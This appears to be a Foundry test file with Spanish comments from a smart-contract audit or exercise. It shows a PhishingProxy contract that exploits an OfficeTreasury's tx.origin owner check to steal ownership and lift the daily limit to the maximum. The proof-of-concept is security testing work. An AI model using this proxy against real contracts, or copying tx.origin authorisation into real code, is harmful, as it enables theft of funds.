// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../src/05_OfficeTreasury.sol";

// Contrato intermediario que el atacante usa para explotar tx.origin
contract PhishingProxy {
    OfficeTreasury public target;

    constructor(address _target) {
        target = OfficeTreasury(_target);
    }

    // El atacante engaña al owner para que llame a esta función.
    // Como tx.origin sigue siendo el owner, el modifier onlyOwner lo permite.
    function steal(address newOwner) external {
        target.changeOwner(newOwner);
    }

    // También puede drenar fondos cambiando el dailyLimit
    function drainLimit() external {
        target.setDailyLimit(type(uint256).max);
    }
}

contract Test05_OfficeTreasury is Test {
    OfficeTreasury public treasury;
    address public owner;
    address public attacker;

    function setUp() public {
        owner    = makeAddr("owner");
        attacker = makeAddr("attacker");

        vm.startPrank(owner);
        treasury = new OfficeTreasury();
        vm.stopPrank();

        // Fondear tesorería
        vm.deal(address(treasury), 5 ether);
    }

    /// @notice A-05-01: tx.origin permite que un contrato intermediario malicioso
    ///         llame a changeOwner en nombre del owner real.
    ///         vm.prank(from, txOrigin): msg.sender = proxy, tx.origin = owner
    function test_txOrigin_phishing_changeOwner() public {
        // El atacante despliega un proxy malicioso
        vm.prank(attacker);
        PhishingProxy proxy = new PhishingProxy(address(treasury));

        // Simulación del ataque:
        //   msg.sender = address(proxy)   ← llamada desde el proxy
        //   tx.origin  = owner            ← el owner fue el que inicio la tx (victima)
        // El modifier usa tx.origin == owner → lo autoriza aunque venga del proxy
        vm.prank(address(proxy), owner);
        proxy.steal(attacker);

        // El atacante ahora es el dueño de la tesorería
        assertEq(treasury.owner(), attacker, "Atacante robo el ownership via tx.origin");
    }

    /// @notice A-05-01: El atacante también puede subir el límite diario a max.
    function test_txOrigin_phishing_unlimitedDailyLimit() public {
        vm.prank(attacker);
        PhishingProxy proxy = new PhishingProxy(address(treasury));

        uint256 limitBefore = treasury.dailyLimit();
        assertEq(limitBefore, 1 ether);

        // msg.sender = proxy, tx.origin = owner → modifier autorizado
        vm.prank(address(proxy), owner);
        proxy.drainLimit();

        assertEq(
            treasury.dailyLimit(),
            type(uint256).max,
            "Limite diario elevado a max por tx.origin exploit"
        );
    }

    /// @notice M-05-01: El owner puede subir el límite diario sin restricciones.
    ///         Usamos vm.prank(owner, owner) para que tanto msg.sender como tx.origin sean owner.
    function test_dailyLimit_noUpperBound() public {
        // msg.sender = owner, tx.origin = owner (acceso directo, sin intermediario)
        vm.prank(owner, owner);
        treasury.setDailyLimit(type(uint256).max);

        assertEq(treasury.dailyLimit(), type(uint256).max);
    }
}
